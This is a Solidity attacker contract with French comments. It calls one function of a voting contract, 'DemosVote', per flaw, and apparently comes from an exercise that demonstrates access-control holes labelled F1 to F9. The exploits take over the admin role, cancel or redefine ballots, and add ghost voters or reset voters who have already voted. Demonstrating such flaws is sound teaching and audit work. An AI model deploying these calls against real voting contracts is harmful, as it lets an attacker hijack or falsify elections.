// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

// Interface minimale : ne depend que des signatures communes aux deux versions.
interface IDemosVote {
    function creerScrutin(string memory question, string[] memory options, uint dureeHeures) external;
    function cloturerScrutin() external;
    function prolongerVote(uint nouvellesHeures) external;
    function inscrireElecteur(address compte) external;
    function desinscrireElecteur(address compte) external;
    function voter(uint indexOption) external;
    function modifierAdministrateur(address nouveauAdmin) external;
    function annulerScrutin() external;
}

// Contrat d'attaque : chaque fonction exploite une faille de l'etape 1 (F1 a F9).
// Le contrat attaquant agit comme un compte ordinaire (msg.sender = adresse de ce contrat).
contract DemosVoteAttaquant {
    IDemosVote public immutable cible;

    constructor(address _cible) {
        cible = IDemosVote(_cible);
    }

    // F1 : n'importe qui redefinit le scrutin en cours
    function f1_redefinirScrutin(string memory question, string[] memory options, uint duree) external {
        cible.creerScrutin(question, options, duree);
    }

    // F3 : n'importe qui cloture le scrutin a tout moment
    function f3_cloturer() external {
        cible.cloturerScrutin();
    }

    // F4 : n'importe qui modifie la date de fin (prolongation ou raccourcissement)
    function f4_modifierDuree(uint heures) external {
        cible.prolongerVote(heures);
    }

    // F5 : prise de controle du role administrateur
    function f5_prendreAdministration() external {
        cible.modifierAdministrateur(address(this));
    }

    // F6 : annulation silencieuse du scrutin
    function f6_annuler() external {
        cible.annulerScrutin();
    }

    // F7 : inscription d'un electeur fantome
    function f7_inscrireFantome(address fantome) external {
        cible.inscrireElecteur(fantome);
    }

    // F8 : reinscription d'un electeur qui a deja vote (reinitialise aVote)
    function f8_reinscrire(address compte) external {
        cible.inscrireElecteur(compte);
    }

    // F9 : desinscription d'un electeur apres son vote
    function f9_desinscrire(address compte) external {
        cible.desinscrireElecteur(compte);
    }

    // Vote depuis le compte de l'attaquant (utilise pour F8, F9 et F10)
    function voter(uint indexOption) external {
        cible.voter(indexOption);
    }
}
